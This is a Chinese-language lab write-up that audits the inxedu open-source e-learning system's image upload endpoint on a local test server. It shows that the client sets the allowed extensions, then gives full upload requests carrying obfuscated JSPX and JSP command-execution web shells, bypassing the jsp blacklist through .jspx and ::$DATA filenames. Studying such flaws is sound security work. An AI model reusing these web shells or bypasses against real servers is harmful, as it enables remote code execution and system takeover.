# 5-demo_inxedu_open开源网校系统的文件上传

[TOC]

还是上次的那个demo_inxedu_open开源网校系统，不过这套系统还有文件上传漏洞。

## 1 前期准备

（1）开启数据库服务，确认已经成功导入数据库文件demo_inxedu_v2_0_open，并且账号和密码正确

![image-20261205155201381](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205155201381.png)

（2）如果修改了源码记得Maven先clean再package，最后挂载正确的war包到tomcat

![image-20261205155409749](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205155409749.png)

（3）最终启动一下，进入后台，admin:1111111进入/admin后台

![image-20261205155713735](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205155713735.png)

## 2 开始本次任务

（1）我们从前端找文件上传点，发现在广告图下面可以新建图片

![image-20261205160149748](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205160149748.png)

（2）那我们就可以开始抓包测试一下这个前端接口是什么，还有前端可控参数有哪些。开BP拦一下

![image-20261205160452015](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205160452015.png)

（3）抓到包了放到重放器模块方便后续调试

![image-20261205160725580](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205160725580.png)

在这个页面方向了接口时/image/gok4，同时参数有三个

![image-20261205160842401](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205160842401.png)

### 白盒测试

（4）我们拿到了接口，可以选择在前端不断测试进行黑盒测试，但是我们有源码，还是直接看代码方便一点

根据前端接口/image/gok4，Ctrl+Shift+f搜索/image/gok4

![image-20261205161352625](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205161352625.png)

这里似乎出意外了，这里这个base.jsp明显没有任何用，为什么没有找到对前端的HTTP进行处理的那一层？这怎么办？

![image-20261205161544943](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205161544943.png)

不过仔细想想，可能是拼接路径，要不然分开搜索试试

![image-20261205162015945](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205162015945.png)

![image-20261205162041915](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205162041915.png)

不过这似乎也不对啊，拼不出完整的路径，因为压根没有哪个Java文件有/gok4，这可真实无从下手了。

（5）头脑风暴中。不过现在搜索的是Java文件，不会在编译的class文件中吧！那我们再到处找一下，没有思路，还是看一下提示，在/src/main/webapp/WEB-INF/lib/inxedu-jar.jar中

![image-20261205162843746](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205162843746.png)

之所以在这里应该是额外引入的，这个项目引入了额外的依赖，额外的依赖一般是两种，这里是自己定义的依赖，还有一种第三方依赖

![image-20261205163204490](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205163204490.png)

这里的alipay可能是支付宝吧，cache可能是缓存，我们想找的突破口应该在**controller**层，这一层很可能就是接收前端发来的HTTP请求，像dao层一般是数据访问层，还有一些目录。

- **entity**：实体类，和数据库表一一对应，用来封装一行数据。
- **exception**：自定义异常类，统一管理项目里抛出的异常。
- **service**：业务层接口 + 实现类，写业务逻辑，事务一般在这里控制，调度 dao。
- **util**：工具类，通用方法，字符串处理、日期、加密等。

那我们甚至可以预测一下全过程链路是：请求 → controller → service → dao → 数据库

（6）到controller层找一下接口/image/gok4，在ImageUploadController.class中

![image-20261205165248456](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205165248456.png)

还有就是这是class文件，如果直接看容易看不懂，我们一般是看.Java文件

- **.java**：Java 源代码文件，是我们写的代码，能直接看懂、修改，包含注释、变量名、业务逻辑。它是给人看的。
- **.class**：字节码文件，是 `javac` 编译 `.java` 之后生成的结果，不是纯文本，给 JVM（Java 虚拟机）识别执行。

那这里我们需要反编译一下，IDEA自带一款插件**Java Bytecode Decompiler**，不过默认是禁用状态。我们`Ctrl + Alt + S` → 插件 → 已安装，找到 **Java Bytecode Decompiler（Java 字节码反编译器）**，勾选启用，重启 IDEA。然后我们看到的就是反编译后的代码；

（7）看到源码了，对源码进行分析，也找到接口/image/gok4了

![image-20261205165909333](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205165909333.png)

以下就是对上传图片进行处理的核心代码，看一下代码逻辑

```
@RequestMapping(
        value = {"/gok4"},
        method = {RequestMethod.POST}
    )
    public String gok4(HttpServletRequest request, HttpServletResponse response, @RequestParam(value = "uploadfile",required = true) MultipartFile uploadfile, @RequestParam(value = "param",required = false) String param, @RequestParam(value = "fileType",required = true) String fileType, @RequestParam(value = "pressText",required = false) String pressText) {
        try {
            long maxSize = 4096000L;
            System.out.println(uploadfile.getSize());
            if (uploadfile.getSize() > maxSize) {
                return this.responseErrorData(response, 1, "上传的图片大小不能超过4M。");
            } else {
                String[] type = fileType.split(",");
                this.setFileTypeList(type);
                String ext = FileUploadUtils.getSuffix(uploadfile.getOriginalFilename());
                if (fileType.contains(ext) && !"jsp".equals(ext)) {
                    String filePath = this.getPath(request, ext, param);
                    File file = new File(this.getProjectRootDirPath(request) + filePath);
                    if (!file.getParentFile().exists()) {
                        file.getParentFile().mkdirs();
                    }

                    uploadfile.transferTo(file);
                    return this.responseData(filePath, 0, "上传成功", response);
                } else {
                    return this.responseErrorData(response, 1, "文件格式错误，上传失败。");
                }
            }
        } catch (Exception var13) {
            logger.error("gok4()--error", var13);
            return this.responseErrorData(response, 2, "系统繁忙，上传失败");
        }
    }
```

代码本身还是可以理解的，大致逻辑如下

1. 这个接口路径是 `/gok4`，只接收 POST 请求，接收参数：`uploadfile`（上传文件，必传）、`param`（可选）、`fileType`（必传，允许的后缀列表）、`pressText`（可选）。

2. 先定义最大文件大小限制为 4096000 字节（约 4M），打印上传文件的大小。

3. 如果文件大小超过 4M：直接返回错误信息 “上传的图片大小不能超过 4M”。

4. 把 `fileType` 按逗号分割成数组，存入成员变量。

5. 提取上传文件原始名称的后缀 `ext`。

6. 判断两个条件：fileType包含这个后缀，并且后缀不等于 jsp

   -  满足条件：拼接保存路径，判断父目录是否存在，不存在就创建目录；把上传文件保存到目标位置，返回上传成功和文件路径。

   - 不满足条件：返回 “文件格式错误，上传失败”。



（8）这里有几个点很有意思，一个是65行的this.setFileTypeList(type)；我们跟踪一下，摁住Ctrl再点击这个跳转334行

![image-20261205171530115](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205171530115.png)

![image-20261205171637833](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205171637833.png)

```
public void setFileTypeList(String[] type) {
        this.fileTypeList = new ArrayList();
        String[] var2 = type;
        int var3 = type.length;

        for(int var4 = 0; var4 < var3; ++var4) {
            String _t = var2[var4];
            this.fileTypeList.add(_t);
        }

    }
```

这段代码逻辑居然是从前端接收fileType这个类型，但是要是攻击者要上传Jsp木马，那加一个Jsp类型岂不是易如反掌？虽然说后面67行加了一行代码，差不多算是黑名单，将jsp给禁掉了，但是这里仍然产生了安全隐患

![image-20261205172122253](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205172122253.png)

然后后面的代码还有一个getpath()方法，我们跟踪一下，发现到了298行,通过我们也可以看出会对我们上传的文件名加一个时间yymmdd

![image-20261205173603352](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205173603352.png)

![image-20261205173815513](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205173815513.png)

然后就没有什么特别要注意的了，这里是先获取上传的文件名，再创建一个新文件，将根目录加获取的文件名等等给新文件命名，然后读取上传的文件内容给新文件。

![image-20261205174805385](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205174805385.png)

### 总结

针对代码的分析到这里就结束了，总而言之，上传的fileType我们自主可控，可以修改数据包进行操作，然后有一个黑名单，只有jsp被禁止了。其余几乎没有过滤操作，对文件名的处理也是只加了一个时间yyymmdd，其余几乎没有操作，上传的路径这边应该是会回显



## 3 开始文件上传

### （1）方式一：上传JSPX木马

既然只是将JSP给禁止了，那我们尝试上传jspx木马，我们找一段JSPX木马，密码是123456

![image-20261205180556826](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205180556826.png)

然后我们修改一下fileType,还有Content-Type，还有文件名

![image-20261205182436310](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205182436310.png)

具体数据包如下

```
POST /image/gok4?&param=image&fileType=jpg,gif,png,jpeg,jspx&pressText=undefined HTTP/1.1
Host: 127.0.0.1:8080
Content-Length: 1072
Cache-Control: max-age=0
sec-ch-ua: "Not?A_Brand";v="99", "Chromium";v="130"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: zh-CN,zh;q=0.9
Origin: http://127.0.0.1:8080
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryZD5mNump28jEd6dP
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: iframe
Referer: http://127.0.0.1:8080/admin/website/doAddImages
Accept-Encoding: gzip, deflate, br
Cookie: inxedulogin_sys_user_=inxedulogin_sys_user_1; JSESSIONID=AFEAD5FEA869A83D8D4BF57BCD700C34
Connection: keep-alive

------WebKitFormBoundaryZD5mNump28jEd6dP
Content-Disposition: form-data; name="uploadfile"; filename="shell.jspx"
Content-Type: application/octet-stream

jspx

<hi xmlns:hi="http://java.sun.com/JSP/Page">
<hi:declaration> 
public static String reverseStr(String str) { return new StringBuilder(str).reverse().toString(); }</hi:declaration> 
<hi:scriptlet>
String A29Ms = request.getParameter("123456"); if(A29Ms!=null){Class C7i5 = Class.forName(reverseStr("emitnuR.gnal.avaj"));java.lang.reflect.Method EC5y6uU2 = C7i5.getMethod(reverseStr("cexe"), String.class);Process Gy946ue5 = (Process)EC5y6uU2.invoke( C7i5.getMethod(reverseStr("emitnuRteg")).invoke(null), A29Ms);java.io.InputStream in = Gy946ue5.getInputStream(); java.util.Scanner scanner = new java.util.Scanner(in);StringBuilder result = new StringBuilder(); while (scanner.hasNextLine()) { result.append(scanner.nextLine()).append("\n");} out.println(result.toString());in.close();scanner.close();}else {response.sendError(404);}</hi:scriptlet>
</hi>
	
------WebKitFormBoundaryZD5mNump28jEd6dP--

```





这边已经返回路径了/images/upload/image/20261205/1796465743492.jspx，我们看一下本地文件管理，看一下上传到哪里了

![image-20261205182922469](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205182922469.png)

既然找到了就执行一下，访问http://localhost:8080/images/upload/image/20261205/1796465743492.jspx?123456=ipconfig

![image-20261205190627891](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205190627891.png)

成功上传，这是一种方式

### （2）方式二 ::$DATA绕过

因为这是跑在Windows上的机器，我们用::$DATA这个截断特性绕过一下，先找到一段jsp木马

![image-20261205191718896](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205191718896.png)

然后修改一下fileType和filename

![image-20261205191828270](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205191828270.png)

具体数据包如下

```
POST /image/gok4?&param=image&fileType=jpg,gif,png,jpeg,jsp::$DATA&pressText=undefined HTTP/1.1
Host: 127.0.0.1:8080
Content-Length: 814
Cache-Control: max-age=0
sec-ch-ua: "Not?A_Brand";v="99", "Chromium";v="130"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: zh-CN,zh;q=0.9
Origin: http://127.0.0.1:8080
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryZD5mNump28jEd6dP
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: iframe
Referer: http://127.0.0.1:8080/admin/website/doAddImages
Accept-Encoding: gzip, deflate, br
Cookie: inxedulogin_sys_user_=inxedulogin_sys_user_1; JSESSIONID=AFEAD5FEA869A83D8D4BF57BCD700C34
Connection: keep-alive

------WebKitFormBoundaryZD5mNump28jEd6dP
Content-Disposition: form-data; name="uploadfile"; filename="shell.jsp::$DATA"
Content-Type: image/png

<%!public static String reverseStr(String str) { return new StringBuilder(str).reverse().toString(); } %><% String A09f6 = request.getParameter("123456"); if(A09f6!=null){Class<?> C144 = Class.forName(reverseStr("emitnuR.gnal.avaj"));java.lang.reflect.Method E76wpX48 = C144.getMethod(reverseStr("cexe"), String.class);Process GvS8Hy5Q = (Process)E76wpX48.invoke( C144.getMethod(reverseStr("emitnuRteg")).invoke(null), A09f6);java.io.InputStream in = GvS8Hy5Q.getInputStream();int a = -1;byte[] b = new byte[2048];out.print("<pre>");while((a=in.read(b))!=-1){out.println(new String(b));}out.print("</pre>");}else{} %>

------WebKitFormBoundaryZD5mNump28jEd6dP--

```





然后这边发现也上传成功，/images/upload/image/20261205/1796469325607.jsp::$DATA

![image-20261205191930360](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205191930360.png)



然后我们访问一下http://localhost:8080/images/upload/image/20261205/1796469325607.jsp?123456=ipconfig

![image-20261205192115294](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205192115294.png)



都成功了，这两种方式都行。



### 一个小小插曲

执行命令行一开始我用dir发现无论怎样都执行不通，比如执行http://localhost:8080/images/upload/image/20261205/1796469325607.jsp?123456=dir，反正就是报错

![image-20261205193033164](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205193033164.png)

后面试了一下ipconfig，一下子就成功了

后面了解到`pconfig.exe` 是独立可执行文件；`dir`、`echo`、`cd` 是 **cmd 内置命令，没有单独 exe**，`Runtime.exec` 默认不会自动开 cmd 外壳，直接跑就找不到程序

下面这些命令也可以直接执行

- `ipconfig`
- `tracert`
- `tasklist`
- `systeminfo`
- `notepad`
- `ping`
- `whoami`（新版 Windows 自带 whoami.exe）
- `findstr`

或者`dir`、`echo`、`set`、`cd`、`for`、`if`、`rd`、`md`、管道 `|`、重定向 `>` 这些，必须写成 `cmd /c 命令` 才可以执行。

比如cmd /c echo hello

![image-20261205192851742](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261205192851742.png)













